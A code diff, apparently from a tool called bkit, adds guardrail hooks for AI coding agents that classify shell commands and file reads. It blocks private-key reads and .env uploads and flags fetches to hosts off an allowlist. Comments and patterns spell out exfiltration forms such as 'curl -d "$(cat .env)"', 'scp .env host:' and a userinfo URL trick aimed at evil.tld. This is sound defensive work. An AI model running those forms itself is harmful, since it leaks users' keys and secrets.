+ const PRIVATE_KEY_RE = /(?:^|\/)id_(?:rsa|dsa|ecdsa|ed25519)(?:_sk)?$|\.(?:pem|p12|pfx|key)$/i;
+ /** Programs that print the content of the files they are given. */
+ const CONTENT_READERS = new Set(
+   "cat tac nl head tail less more bat base64 base32 xxd od hexdump strings cut sort uniq fold rev paste column diff grep egrep fgrep rg ag sed awk".split(
+     " ",
+   ),
+ );
+ /** `openssl` subcommands that print the private key they read, unless told to print none. */
+ const OPENSSL_KEY_PRINTERS = new Set(["rsa", "dsa", "ec", "pkey", "pkcs8", "pkcs12", "storeutl"]);
+ /** `openssl` subcommands that print an encoding of whatever file they read with `-in`. */
+ const OPENSSL_ENCODERS = new Set(["base64", "enc", "asn1parse"]);
+ /** Names a key-file glob is tried against, and plain names a narrow glob must not match. */
+ const KEY_NAME_SAMPLES = ["id_rsa", "id_dsa", "id_ecdsa", "id_ed25519", "id_ed25519_sk"].concat(
+   ["pem", "p12", "pfx", "key"].map((ext) => "k." + ext),
+ );
+ const PLAIN_NAME_SAMPLES = ["k", "k.txt"];
+
+ /** Sanitize the inside of a `[...]` glob class so `new RegExp` never throws `SyntaxError`. */
+ function globClassSource(raw) {
+   const negated = raw.startsWith("!") || raw.startsWith("^");
+   const body = negated ? raw.slice(1) : raw;
+   const esc = (c) => c.replace(/[\\\]^-]/g, "\\$&");
+   if (!body) return "\\[" + esc(raw) + "\\]";
+   let out = "";
+   for (let i = 0; i < body.length; i++) {
+     if (i + 2 < body.length && body[i + 1] === "-") {
+       const lo = body[i];
+       const hi = body[i + 2];
+       if (lo.charCodeAt(0) <= hi.charCodeAt(0)) out += `${esc(lo)}-${esc(hi)}`;
+       i += 2;
+     } else {
+       out += esc(body[i]);
+     }
+   }
+   if (!out) return negated ? "." : "(?!.)";
+   return `[${negated ? "^" : ""}${out}]`;
+ }
+
+ /** The regex source for one shell glob: `*`, `?`, `[...]` and `{a,b}`. */
+ function globSource(glob) {
+   let re = "";
+   for (let i = 0; i < glob.length; i++) {
+     const ch = glob[i];
+     const close = ch === "[" ? glob.indexOf("]", i + 2) : ch === "{" ? glob.indexOf("}", i) : -1;
+     if (ch === "*") re += ".*";
+     else if (ch === "?") re += ".";
+     else if (ch === "[" && close > 0) re += globClassSource(glob.slice(i + 1, close));
+     else if (ch === "{" && close > 0) {
+       re +=
+         "(?:" +
+         glob
+           .slice(i + 1, close)
+           .split(",")
+           .map(globSource)
+           .join("|") +
+         ")";
+     } else re += ch.replace(/[.*+?^$()|[\]\\{}]/g, "\\$&");
+     if (close > 0 && (ch === "[" || ch === "{")) i = close;
+   }
+   return re;
+ }
+
+ /**
+  * Whether a file word names a private-key file, or is a glob that can match one: a glob
+  * under a `.ssh/` folder that can match a key name (`~/.ssh/*`, not `~/.ssh/*.pub`), or one
+  * that can match a key name and no plain name (`*.pem`, `id_rs?`, `id_{rsa,dsa}`, not `*`).
+  */
+ function mayNameKeyFile(word) {
+   const p = String(word || "").replace(/\\/g, "/");
+   if (PRIVATE_KEY_RE.test(p)) return true;
+   if (!/[*?[{]/.test(p)) return false;
+   let base = null;
+   try {
+     base = new RegExp("^" + globSource(p.split("/").pop()) + "$", "i");
+   } catch {
+     base = null;
+   }
+   if (!base) return false;
+   if (!KEY_NAME_SAMPLES.some((n) => base.test(n))) return false;
+   return /(?:^|\/)\.ssh\//.test(p) || !PLAIN_NAME_SAMPLES.some((n) => base.test(n));
+ }
+
+ /** Whether a file word names an env / secrets file (`.env`, `.env.*` except `.env.example`). */
+ function namesEnvFile(word) {
+   return secretFileKind(word) === "env";
+ }
+
+ /** Options that upload the file named by their value (`curl -T`, `wget --post-file`). */
+ const UPLOAD_OPTIONS = new Set(["-T", "--upload-file", "--post-file", "--body-file"]);
+
+ /**
+  * The file `names` accepts that one parsed command sends off the machine, else null: an
+  * `@file` word of any program (`curl -d @key.pem`, `-F f=@key.pem`), a curl / wget upload
+  * option's value, or a local source operand of `scp` / `rsync` whose destination is
+  * `host:...`.
+  */
+ function fileSentBy(c, names) {
+   const words = c.words;
+   for (let i = 1; i < words.length; i++) {
+     const at = /(?:^-[A-Za-z]|^|=)@([^;]+)/.exec(words[i]);
+     if (at && names(at[1])) return at[1];
+     const eq = words[i].startsWith("--") ? words[i].indexOf("=") : -1;
+     const [name, value] =
+       eq > 0 ? [words[i].slice(0, eq), words[i].slice(eq + 1)] : [words[i], words[i + 1]];
+     const uploads = (c.program === "curl" || c.program === "wget") && UPLOAD_OPTIONS.has(name);
+     if (uploads && names(value)) return value;
+   }
+   if (c.program !== "scp" && c.program !== "rsync") return null;
+   const remote = (w) => /^[^/]*:/.test(w);
+   const ops = operands(words.slice(1), VALUE_OPTIONS[c.program]);
+   if (ops.length < 2 || !remote(ops.at(-1))) return null;
+   return ops.slice(0, -1).find((w) => !remote(w) && names(w)) || null;
+ }
+
+ /**
+  * The key file one parsed `git` or `openssl` command prints, else null: `git show` /
+  * `git cat-file` of `rev:path`, `git diff --no-index`, an `openssl` encoder's `-in` file, or
+  * a key printer's input unless it prints only the public key or nothing (`-pubout`,
+  * `-noout`, `pkcs12 -nokeys`, each without `-text`).
+  */
+ function keyPrintedByTool(c) {
+   const words = c.words;
+   const g = parseGit(words);
+   if (g && (g.sub === "show" || g.sub === "cat-file")) {
+     const file = g.args.map((a) => a.slice(a.indexOf(":") + 1 || a.length)).find(mayNameKeyFile);
+     return file || null;
+   }
+   if (g)
+     return g.sub === "diff" && g.long.has("--no-index")
+       ? g.args.find(mayNameKeyFile) || null
+       : null;
+   if (c.program !== "openssl") return null;
+   const sub = words[1];
+   const inAt = words.findIndex((w) => w === "-in" || w.startsWith("-in="));
+   const named =
+     inAt < 0 ? null : words[inAt].startsWith("-in=") ? words[inAt].slice(4) : words[inAt + 1];
+   const input = sub === "storeutl" ? words.at(-1) : named;
+   if (!mayNameKeyFile(input)) return null;
+   if (OPENSSL_ENCODERS.has(sub)) return input;
+   if (!OPENSSL_KEY_PRINTERS.has(sub)) return null;
+   const has = (o) => words.includes(o);
+   const quiet = has("-pubout") || has("-noout") || (sub === "pkcs12" && has("-nokeys"));
+   return quiet && !has("-text") ? null : input;
+ }
+
+ /**
+  * The key file one parsed content reader prints, else null: an operand of `cat`, `head`,
+  * `grep` and the like (after a grep / sed / awk pattern unless an option supplies it, and
+  * skipping option values such as `grep -A 2`), or `dd if=`. An in-place `sed -i` prints
+  * nothing.
+  */
+ function keyPrintedByReader(c) {
+   const words = c.words;
+   if (c.program === "dd") {
+     const input = (words.find((w) => w.startsWith("if=")) || "").slice(3);
+     return mayNameKeyFile(input) ? input : null;
+   }
+   if (!CONTENT_READERS.has(c.program)) return null;
+   if (c.program === "sed" && words.some((w) => /^-[a-zA-Z]*i|^--in-place/.test(w))) return null;
+   const ops = operands(words.slice(1), VALUE_OPTIONS[c.program]);
+   const scripted = PATTERN_HEADS.has(c.program) || c.program === "sed" || c.program === "awk";
+   const files = scripted && !patternFromOption(words) ? ops.slice(1) : ops;
+   return files.find(mayNameKeyFile) || null;
+ }
+
+ /**
+  * The private-key file whose content one of the parsed commands exposes, else null:
+  * printed (a reader, a `<` input file, `git show`, `dd`, a key-printing `openssl`
+  * subcommand) or sent off the machine (`curl -d @key`, `scp key host:`). A key passed to
+  * a program that only uses it (`ssh -i`, `curl --cacert`, `openssl x509 -in`), a write
+  * destination (`-out`, `-keyout`, `ssh-keygen -f`) and a word that only names it
+  * (`git rm`, `git commit -m`, `ls`) does not expose it.
+  */
+ function privateKeyContentRead(cmds) {
+   for (const c of cmds) {
+     if (mayNameKeyFile(c.stdinFile)) return c.stdinFile;
+     const key = fileSentBy(c, mayNameKeyFile) || keyPrintedByTool(c) || keyPrintedByReader(c);
+     if (key) return key;
+   }
+   return null;
+ }
+
+ /** Whether one parsed command is a curl / wget call that sends a request body (`-d`, `-F`, `--data*`, `--post-data`, `--json`). */
+ function sendsRequestBody(c) {
+   if (c.program !== "curl" && c.program !== "wget") return false;
+   return c.words.some(
+     (w) =>
+       /^-[A-Za-z]*[dFT]$/.test(w) || /^--(?:data|form|json|post-data|body-data|upload)/.test(w),
+   );
+ }
+
+ /**
+  * The env file one of the parsed commands sends off the machine, else null: a file operand
+  * (`curl -T .env ...`, `scp .env host:`), or its values, read by one command of the line
+  * and sent by another (`curl -d "$(cat .env)" ...`, `cat .env | curl -d @- ...`), or read
+  * by a `$(…)` inside a curl / wget header or address (`curl "https://h/?k=$(cat .env)"`).
+  */
+ function envSentOffMachine(cmds) {
+   for (const c of cmds) {
+     const file = fileSentBy(c, namesEnvFile);
+     if (file) return file;
+   }
+   const sends = cmds.some(sendsRequestBody);
+   for (const c of cmds) {
+     const read = shellSecretRead([c]);
+     if (!read || read.kind !== "env") continue;
+     if (sends || substitutedIntoFetch(cmds, c)) return read.path;
+   }
+   return null;
+ }
+
+ /** Whether `inner` runs inside a `$(…)` substitution that is a word of a curl / wget call in `cmds`. */
+ function substitutedIntoFetch(cmds, inner) {
+   return cmds.some(
+     (c) =>
+       (c.program === "curl" || c.program === "wget") &&
+       c.words.some((w) => w.includes("\u0000")) &&
+       c.scope.length < inner.scope.length &&
+       c.scope.every((s, i) => inner.scope[i] === s),
+   );
+ }
+
+ /**
+  * True when some parsed command (`shellCommands`) INVOKES curl or wget, including inside
+  * `sh -c '…'`, `$(…)`, backticks and `( … )`.
+  *
+  * A token that only appears as an argument (`grep -n 'curl' file`) is not a program.
+  */
+ function usesFetch(cmds) {
+   return cmds.some((c) => c.program === "curl" || c.program === "wget");
+ }
+
+ /** Repo-relative path of the install-written network allowlist every host's hook reads. */
+ const NETWORK_ALLOWLIST_FILE = path.join(".bkit", "allowlist.json");
+
+ /**
+  * The network allowlist file for a hook call: walking up from each of `dirs` in turn,
+  * the first `.bkit/allowlist.json` found. A directory holding `.git` (the repo root)
+  * ends that walk. null when none is found.
+  */
+ function findNetworkAllowlist(dirs) {
+   for (const start of dirs) {
+     let dir = path.resolve(start);
+     for (;;) {
+       const file = path.join(dir, NETWORK_ALLOWLIST_FILE);
+       if (fs.existsSync(file)) return file;
+       const parent = path.dirname(dir);
+       if (parent === dir || fs.existsSync(path.join(dir, ".git"))) break;
+       dir = parent;
+     }
+   }
+   return null;
+ }
+
+ /**
+  * Hosts come from `.bkit/allowlist.json`, the one install-written artifact carrying the
+  * resolved network allowlist (the shipped egress registry union the consumer's
+  * `allowed-domains`); every host's hook reads it, found from the hook call's
+  * directories (`hookContext`). There is NO hardcoded fallback list: absent or unreadable,
+  * this returns empty and every host is treated as unknown.
+  */
+ function loadNetworkAllowlistBases(dirs) {
+   const bases = new Set();
+   try {
+     const p = findNetworkAllowlist(dirs);
+     if (p) {
+       const doc = JSON.parse(fs.readFileSync(p, "utf8"));
+       const domains = Array.isArray(doc.domains) ? doc.domains : [];
+       for (const d of domains) {
+         const b = String(d).replace(/^\*\./, "").trim();
+         if (b) bases.add(b);
+       }
+     }
+   } catch {
+     /* corrupt allowlist → empty set: every host reads as unknown; never crashes */
+   }
+   return bases;
+ }
+
+ /**
+  * The HOST of every `http(s)://…` URL in the words of the parsed curl / wget commands
+  * (`usesFetch`); a URL in another command or inside its quoted text is not fetched.
+  *
+  * Strict: only an explicit scheme counts; a scheme-less token (`./deploy.sh`,
+  * `pkg.json`) is never read as a URL.
+  */
+ function extractUrlHosts(cmds) {
+   const hosts = [];
+   const words = cmds.filter((c) => usesFetch([c])).flatMap((c) => c.words);
+   for (const m of words.join(" ").matchAll(/\bhttps?:\/\/([^\s"'`\\|;&<>()]+)/gi)) {
+     // Authority ends at the first /, ? or #.
+     let authority = m[1].split(/[/?#]/)[0];
+     // Strip userinfo — `https://github.com@evil.tld/` is a request to evil.tld.
+     const at = authority.lastIndexOf("@");
+     if (at >= 0) authority = authority.slice(at + 1);
+     // Strip port.
+     authority = authority.split(":")[0];
+     if (authority) hosts.push(authority.toLowerCase());
+   }
+   return hosts;
+ }
+
+ /** Suffix match on host labels — `github.com` covers `api.github.com`, not `github.com.evil.tld`. */
+ function hostMatchesBase(host, base) {
+   const b = String(base).toLowerCase();
+   return host === b || host.endsWith("." + b);
+ }
+
+ /**
+  * True when EVERY URL the parsed commands fetch targets an allowlisted host.
+  *
+  * Only each URL's host is consulted, never the rest of the command (query params,
+  * headers). No parseable URL, or any host off the list → false. `dirs` locate the
+  * allowlist (`hookContext`).
+  */
+ function curlWgetHostAllowed(cmds, dirs) {
+   const hosts = extractUrlHosts(cmds);
+   if (hosts.length === 0) return false;
+   const bases = loadNetworkAllowlistBases(dirs);
+   return hosts.every((h) => [...bases].some((b) => hostMatchesBase(h, b)));
+ }
+
+ /** A hard-deny verdict: refused on every call, on every host. */
+ function hardVerdict(parts) {
+   return { tier: "deny", table: "hard", ...parts };
+ }
+
+ /**
+  * The tier a trimmed command falls in, first match wins:
+  *   `{ tier: "deny", table: "hard", id, what, fix }` — blocked on every host, every call;
+  *   `{ tier: "refuse-once", id, what, kind? }` — refused on the first call, run on the identical
+  *                                   retry; `kind` is `secret` (adds `path`) or `fetch` (adds
+  *                                   the same command's edit evidence `edits`);
+  *   `{ tier: "ask", id, what }`   — the production tier, which prompts where a host can;
+  *   `{ tier: "edit", edits }`     — the shell used as an edit channel (advisory only);
+  *   null                          — nothing to say (the allow tier).
+  * A lost-work row is hard unless `ctx.workAtRisk(paths, flags)` is false (`branchAtRisk` for
+  * `git branch -D`); an absent check counts as at risk. With nothing at risk a lost-work or
+  * cleanup row runs in a feature worktree and is refused once in the main checkout
+  * (`ctx.guard.location`). `edits` is the evidence from `shellEditTargets`. `host` is the
+  * hook's host; `ctx` is the call's `{ cwd, root, dirs, guard?, workAtRisk?, branchAtRisk? }`
+  * (`hookContext` through `withGuardContext`).
+  */
+ function classifyShell(c, host, ctx) {
+   if (!c) return null;
+   const st = newEvidence(ctx);
+   const cmds = shellCommands(c, st);
+   const denied = denyRule(cmds);
+   if (denied) return { tier: "deny", table: "hard", ...denied };
+   const keyRead = privateKeyContentRead(cmds);
+   if (keyRead) {
+     return hardVerdict({
+       id: "key-read",
+       what: `a command that exposes the content of ${keyRead}, a private-key file`,
+       fix: "NEVER read or send private keys through the shell. Ask the user to run the step that needs the key.",
+     });
+   }
+   const envSent = envSentOffMachine(cmds);
+   if (envSent) {
+     return hardVerdict({
+       id: "env-upload",
+       what: `a command that sends ${envSent}, an env file, off the machine`,
+       fix: "NEVER send a .env file or its values off the machine.",
+     });
+   }
+   const guard = (ctx && ctx.guard) || { mode: "chat", location: "feature" };
+   const hits = tierHits(cmds, guard.location);
+   const rows = hits.map((h) => h.rule);
+   const tiers = hits.map((h) => hitTier(h, guard.location, ctx));
+   const ownerApply = rows.find((r) => r.kind === "decisions-owner");
+   if (ownerApply && guard.mode === "managed") {
+     return hardVerdict({
+       id: ownerApply.id,
+       what: ownerApply.what,
+       fix: "NEVER apply a decision as the owner from a bkit-manage run. Ask the owner to run it.",
+     });
+   }
+   const lostAt = tiers.indexOf("hard");
+   if (lostAt >= 0) {
+     return hardVerdict({
+       id: rows[lostAt].id,
+       what: rows[lostAt].what,
+       fix: "NEVER run this while uncommitted or unpushed work could be lost. Commit or push it first.",
+     });
+   }
+   if (st.limit === "depth" || st.limit === "command-size") {
+     return hardVerdict({
+       id: "analysis-limit",
+       what: `a command whose analysis hit a limit (${st.limit}), so it could hide a guarded command`,
+       fix: "Split it into shorter commands, each within three levels of nesting and 256 KiB.",
+     });
+   }
+   const production = rows.find((r) => r.tier === "production");
+   if (production)
+     return {
+       tier: "ask",
+       id: production.id,
+       what: `${production.program} ${production.subcommands[0]}`,
+     };
+   const once = rows[tiers.indexOf("refuse-once")];
+   if (once) {
+     return {
+       tier: "refuse-once",
+       id: once.id,
+       what: once.what || `${once.program} ${once.subcommands[0]}`,
+     };
+   }
+   const secret = shellSecretRead(cmds);
+   if (secret) {
+     return {
+       tier: "refuse-once",
+       id: "secret-read",
+       kind: "secret",
+       what: `a shell read of ${secret.path}`,
+       path: secret.path,
+     };
+   }
+   if (st.limit) {
+     return {
+       tier: "refuse-once",
+       id: st.limit === "deadline" ? "analysis-deadline" : "analysis-limit-once",
+       what: `a command whose analysis hit a limit (${st.limit}), so it could hide a guarded command`,
+     };
+   }
+   const offList = usesFetch(cmds) && !curlWgetHostAllowed(cmds, ctx.dirs);
+   const edits = typeof shellEditTargets === "function" ? shellEditTargets(cmds, st) : null;
+   const found = edits !== null && hasEditEvidence(edits);
+   if (offList) {
+     const fetched = {
+       tier: "refuse-once",
+       id: "fetch",
+       kind: "fetch",
+       what: "an outbound fetch to a host off the network allowlist",
+     };
+     return found ? { ...fetched, edits } : fetched;
+   }
+   return found ? { tier: "edit", edits } : null;
+ }
+
+ // --- Secret-file read tier: shared by the Claude Code, Cursor and Google Antigravity guardrails
+ // hooks (bkit renders it from one source). Claude's settings.json `Read(...)` rows and
+ // opencode's `permission.read` map list fewer key names; each host maps a verdict to its own
+ // output shape. Needs `secretFileKind` from `guardrails-tiers.js` above it, and
+ // `withGuardContext`, `holdOrRetry` and `ADVICE_HOST_LABELS` from the parts around it.
+
+ /**
+  * The read tier for a file path (`/` or `\` separated), first match wins:
+  *   `{ tier: "hard", path }`        — a private-key file (`mayNameKeyFile`);
+  *   `{ tier: "refuse-once", path }` — an env / secrets file: `.env`, `.env.*` except
+  *                                     `.env.example`;
+  *   null                            — nothing to say.
+  */
+ function classifyRead(filePath) {
+   const p = String(filePath || "").replace(/\\/g, "/");
+   const kind = secretFileKind(p);
+   if (kind === "key") return { tier: "hard", path: p };
+   if (kind === "env") return { tier: "refuse-once", path: p };
+   return null;
+ }
+
+ /**
+  * `{ allow, reason }` for a classified read: a key file is refused on every call; an env file
+  * is refused on the first call and runs on the identical retry in the same session, which is
+  * logged. `call` is `{ hookCtx, session, agent }` (`hookCtx` from `hookContext`). On the retry
+  * `reason` is empty unless the retry log failed.
+  */
+ function readVerdict(v, host, call) {
+   const label = ADVICE_HOST_LABELS[host] || host;
+   if (v.tier === "hard") {
+     return {
+       allow: false,
+       reason: `Blocked by bkit ${label} guardrails: reading private-key material is denied.\nNEVER read ${v.path}.\nAsk the user to supply what you need without putting the key in this conversation.`,
+     };
+   }
+   const ctx = withGuardContext(call.hookCtx);
+   const text = `bkit ${label} guardrails: reading ${v.path} may expose secrets.\nNEVER print secret values.\nPrefer direnv or documented non-secret examples.`;
+   return holdOrRetry(
+     "guardrails",
+     call.session,
+     JSON.stringify(["read", ctx.cwd || "", v.path]),
+     text,
+     {
+       host,
+       session: call.session,
+       agent: call.agent,
+       cwd: ctx.cwd,
+       fid: ctx.guard.fid,
+       rule: "env-read",
+       command: `read ${v.path}`,
+     },
+     ctx.guard,
+   );
+ }
+
+ // --- Guard context: shared across all five guardrails hooks (bkit renders it from one
+ // source). Tells a direct chat from a `/bkit-*` workflow or a bkit-manage run, and a feature
+ // worktree from the main checkout. Needs `fs` and `path` from the host. Every lookup fails
+ // open: an error leaves the call in a chat in a feature worktree.
+
+ const GUARD_FID_RE = /^[0-9]+(?:-[a-z0-9]+)+$/;
+ const GUARD_MONTH_RE = /^[0-9]{6}$/;
+ const GUARD_LOCK_IDLE_MS = 1800 * 1000;
+ const GUARD_GIT_ENV = ["GIT_DIR", "GIT_WORK_TREE", "GIT_INDEX_FILE"];
+
+ /** The context a failed lookup yields. */
+ function guardDefault(root) {
+   return { mode: "chat", location: "feature", fid: null, commonDir: null, root: root || null };
+ }
+
+ /** `{ commonDir, top }` of the repository at `cwd`, or null when git cannot say. */
+ function guardGit(cwd) {
+   const env = { ...process.env };
+   for (const key of GUARD_GIT_ENV) delete env[key];
+   const run = require("node:child_process").spawnSync(
+     "git",
+     ["rev-parse", "--path-format=absolute", "--git-common-dir", "--show-toplevel"],
+     { cwd, env, encoding: "utf-8", timeout: 2000, stdio: ["ignore", "pipe", "ignore"] },
+   );
+   if (run.error || run.status !== 0) return null;
+   const [commonDir, top] = String(run.stdout).split("\n");
+   return commonDir && top ? { commonDir, top } : null;
+ }
+
+ /** Whether any manage run left an `active` marker, readable or not. */
+ function guardManaged(commonDir) {
+   const dir = path.join(commonDir, "bkit-outbox", "manage");
+   let parents = [];
+   try {
+     parents = fs.readdirSync(dir);
+   } catch {
+     // no manage folder: no managed run
+   }
+   for (const parent of parents) {
+     try {
+       if (fs.lstatSync(path.join(dir, parent, "active"), { throwIfNoEntry: false })) return true;
+     } catch {
+       // a marker that cannot be inspected counts as a managed run
+       return true;
+     }
+   }
+   return false;
+ }
+
+ /** Whether the workflow named by a lock line is IN_PROGRESS and stepped within the idle limit. */
+ function guardRunLive(mainRoot, month, fid, workflow) {
+   const rel = path.join("docs", "plans", month, "logs", fid, "status.jsonl");
+   const worktreeCopy = path.join(mainRoot, ".worktrees", fid, rel);
+   const file = fs.existsSync(worktreeCopy) ? worktreeCopy : path.join(mainRoot, rel);
+   let raw = "";
+   try {
+     raw = fs.readFileSync(file, "utf-8");
+   } catch {
+     // no status log: no evidence the holder is alive; the empty text shows no run
+   }
+   let status = null;
+   let lastAt = null;
+   for (const line of raw.split("\n")) {
+     if (line.trim() === "") continue;
+     let row;
+     try {
+       row = JSON.parse(line);
+     } catch {
+       // a malformed log shows no run
+     }
+     if (row === undefined) return false;
+     if (!row || row.workflow !== workflow) continue;
+     if (row.type === "workflow-started") status = "IN_PROGRESS";
+     else if (row.type === "workflow-done" || row.type === "workflow-failed") status = "ended";
+     if (typeof row.at === "string") lastAt = row.at;
+   }
+   const idle = lastAt ? Date.now() - Date.parse(lastAt) : Infinity;
+   return status === "IN_PROGRESS" && idle < GUARD_LOCK_IDLE_MS;
+ }
+
+ /**
+  * Whether `fid` (or, when null, any feature without its own `.worktrees/{FID}` folder) holds a
+  * live workflow lock in the main checkout.
+  */
+ function guardLockLive(mainRoot, fid) {
+   const plans = path.join(mainRoot, "docs", "plans");
+   let months = [];
+   try {
+     months = fs.readdirSync(plans).filter((m) => GUARD_MONTH_RE.test(m));
+   } catch {
+     // no plans folder: no lock
+   }
+   for (const month of months) {
+     const logs = path.join(plans, month, "logs");
+     let fids = [];
+     try {
+       fids = fid ? [fid] : fs.readdirSync(logs);
+     } catch {
+       // no logs folder in this month
+       continue;
+     }
+     for (const candidate of fids) {
+       // a feature running in its own worktree does not make the main checkout workflow context
+       if (!fid && fs.existsSync(path.join(mainRoot, ".worktrees", candidate))) continue;
+       try {
+         const line = fs.readFileSync(path.join(logs, candidate, ".lock"), "utf-8").trim();
+         const workflow = line.split(/\s+/)[1];
+         if (workflow && guardRunLive(mainRoot, month, candidate, workflow)) return true;
+       } catch {
+         // no lock for this feature
+       }
+     }
+   }
+   return false;
+ }
+
+ /**
+  * `{ mode, location, fid, commonDir, root }` for a call's `{ cwd, root, dirs }`. `mode` is
+  * `managed` (a manage `active` marker exists), `workflow` (the feature's workflow lock is
+  * live; in the main checkout, any feature's) or `chat`. `location` is `main` or `feature`.
+  */
+ function guardContext(ctx) {
+   const start = (ctx && (ctx.cwd || ctx.root)) || process.cwd();
+   try {
+     const info = guardGit(start);
+     if (!info) return guardDefault(start);
+     const mainRoot = path.dirname(info.commonDir);
+     const isMain =
+       path.basename(info.commonDir) === ".git" &&
+       fs.realpathSync(info.top) === fs.realpathSync(mainRoot);
+     const slug = path.basename(info.top);
+     const fid =
+       !isMain && path.basename(path.dirname(info.top)) === ".worktrees" && GUARD_FID_RE.test(slug)
+         ? slug
+         : null;
+     let mode = "chat";
+     if (guardManaged(info.commonDir)) mode = "managed";
+     else if (isMain ? guardLockLive(mainRoot, null) : fid && guardLockLive(mainRoot, fid)) {
+       mode = "workflow";
+     }
+     return {
+       mode,
+       location: isMain ? "main" : "feature",
+       fid,
+       commonDir: info.commonDir,
+       root: info.top,
+     };
+   } catch {
+     // the lookup failed: a chat in a feature worktree, the least restrictive context
+     return guardDefault(start);
+   }
+ }
+
+ /** Runs `git args` in `cwd` without the `GIT_*` overrides; `{ ok, out }`, never throws. */
+ function guardRunGit(cwd, args) {
+   const env = { ...process.env };
+   for (const key of GUARD_GIT_ENV) delete env[key];
+   const run = require("node:child_process").spawnSync("git", args, {
+     cwd,
+     env,
+     encoding: "utf-8",
+     timeout: 2000,
+     stdio: ["ignore", "pipe", "ignore"],
+   });
+   const ok = !run.error && run.status === 0;
+   return { ok, out: ok ? String(run.stdout) : "" };
+ }
+
+ /**
+  * Whether a destructive git command would throw away work: `git status` lists any change in
+  * `paths` (the whole tree when empty). A failed or timed-out check, no repository, and
+  * `flags` holding `-x` or `-X` (a clean that also removes ignored files) count as at risk.
+  */
+ function guardWorkAtRisk(cwd, paths, flags) {
+   if ((flags || []).some((f) => f === "-x" || f === "-X")) return true;
+   const args = ["status", "--porcelain=v1", "--untracked-files=normal"];
+   if (paths && paths.length > 0) args.push("--", ...paths);
+   const run = guardRunGit(cwd, args);
+   if (!run.ok) return true;
+   return run.out.trim() !== "";
+ }
+
+ /** Whether any of the branches `names` holds commits neither merged into HEAD nor on a remote; a failed check counts as at risk. */
+ function guardBranchAtRisk(cwd, names) {
+   return (names || []).some((name) => {
+     if (guardRunGit(cwd, ["merge-base", "--is-ancestor", name, "HEAD"]).ok) return false;
+     const remote = guardRunGit(cwd, ["branch", "-r", "--contains", name]);
+     return !remote.ok || remote.out.trim() === "";
+   });
+ }
+
+ /** `ctx` with its guard context under `guard`, and the work-at-risk checks, bound to the checkout, under `workAtRisk` and `branchAtRisk`. */
+ function withGuardContext(ctx) {
+   const guard = guardContext(ctx);
+   const cwd = (ctx && (ctx.cwd || ctx.root)) || guard.root || process.cwd();
+   return {
+     ...ctx,
+     guard,
+     workAtRisk: (paths, flags) => guardWorkAtRisk(cwd, paths, flags),
+     branchAtRisk: (names) => guardBranchAtRisk(cwd, names),
+   };
+ }
+
+ // --- Antigravity hook contract: identical in bkit's three Antigravity hooks (bkit renders
+ // it from one source); the Claude, Codex, Cursor and OpenCode guardrails hooks also include
+ // it for the hold-once functions (`adviseOnceDelivery`, `AG_RETRY_SUFFIX`). Needs `fs`, `os`,
+ // `path` and `crypto` in scope; the host's own code above declares them.
+ //
+ // Live-verified on the agy CLI: PreToolUse stdin is `{ conversationId, toolCall: { name,
+ // args }, workspacePaths, stepIdx, ... }` — no tool_name / tool_input / session_id / cwd.
+ // Args: IDE/CLI `view_file` AbsolutePath / StartLine / EndLine, `write_to_file` /
+ // `replace_file_content` / `multi_replace_file_content` TargetFile; App 2.0 `read_file`
+ // Path / StartLine / EndLine, `write_file` / `edit_file` Path; `run_command` CommandLine /
+ // Cwd. Stdout is `{ decision, reason }`, and only a `deny`'s reason reaches the model.
+
+ /**
+  * Antigravity's envelope in the Claude-family shape bkit's shared engines read. A payload
+  * already in that shape (a consumer's own matcher, a test) passes through unchanged.
+  */
+ function fromAntigravityPayload(payload) {
+   if (!payload || typeof payload !== "object") return payload;
+   if (!payload.toolCall) {
+     agScheduleGateRetryCleanup(payload);
+     return payload;
+   }
+   const args =
+     payload.toolCall.args && typeof payload.toolCall.args === "object" ? payload.toolCall.args : {};
+   const roots = payload.workspacePaths;
+   const root = Array.isArray(roots) && typeof roots[0] === "string" ? roots[0] : undefined;
+   const out = {
+     tool_name: payload.toolCall.name,
+     tool_input: args,
+     session_id: payload.conversationId,
+     cwd:
+       typeof args.Cwd === "string" && args.Cwd
+         ? args.Cwd
+         : typeof payload.cwd === "string" && payload.cwd
+           ? payload.cwd
+           : root,
+     workspace_roots: Array.isArray(roots) ? roots : [],
+   };
+   agScheduleGateRetryCleanup(out);
+   return out;
+ }
+
+ // Model-written labels that differ between two otherwise identical calls.
+ const AG_LABEL_ARGS = new Set(["toolAction", "toolSummary", "Description", "Instruction"]);
+
+ /** The call's identity: tool name plus its arguments, labels dropped, keys sorted. */
+ function agCallSignature(toolName, input) {
+   const args = input && typeof input === "object" ? input : {};
+   const kept = Object.keys(args)
+     .filter((k) => !AG_LABEL_ARGS.has(k))
+     .sort()
+     .map((k) => [k, args[k]]);
+   return JSON.stringify([toolName, kept]);
+ }
+
+ // One record per (hook, conversation): two hooks on the same call each let its retry through.
+ // Per user: on a temp dir users share (Linux `/tmp`) another user's copy cannot be written.
+ function agRetryFile(hook, sessionId) {
+   const safe =
+     typeof sessionId === "string" ? sessionId.replace(/[^a-zA-Z0-9_-]/g, "_").slice(0, 128) : "";
+   const user = typeof process.getuid === "function" ? `-${process.getuid()}` : "";
+   return path.join(
+     os.tmpdir(),
+     `bkit-antigravity-retry${user}`,
+     `${hook}.${safe || "no-session"}.json`,
+   );
+ }
+
+ /**
+  * Delivers an advisory the only way Antigravity shows one to the model: deny the call
+  * with the advisory as the reason, once. The identical call right after is the agent's
+  * retry and is allowed. Fail-open: a retry-store error allows the call — each call is
+  * its own process, so a deny it cannot record would block every retry.
+  */
+ function adviseOnce(hook, sessionId, signature, advisory) {
+   return adviseOnceDelivery(hook, sessionId, signature, advisory).decision;
+ }
+
+ const AG_RETRY_MAX = 32;
+ const AG_SHA256_HEX = /^[0-9a-f]{64}$/;
+ const AG_LOCK_STALE_MS = 250;
+ const AG_LOCK_WAIT_MS = 750;
+ const AG_LOCK_POLL_MS = 5;
+ const AG_SLEEP_BUF =
+   typeof SharedArrayBuffer === "function" ? new Int32Array(new SharedArrayBuffer(4)) : null;
+ const AG_OPEN_READ_FLAGS =
+   fs.constants.O_RDONLY | (fs.constants.O_NOFOLLOW ?? 0) | (fs.constants.O_NONBLOCK ?? 0);
+ const agHandledDeliveries = new Set();
+
+ function agIsOwnedRegular(st) {
+   if (!st || !st.isFile() || st.isSymbolicLink()) return false;
+   return typeof process.getuid !== "function" || st.uid === process.getuid();
+ }
+
+ function agRemoveOwnedRegular(file, ino) {
+   try {
+     const cur = fs.lstatSync(file, { throwIfNoEntry: false });
+     if (agIsOwnedRegular(cur) && cur.ino === ino) {
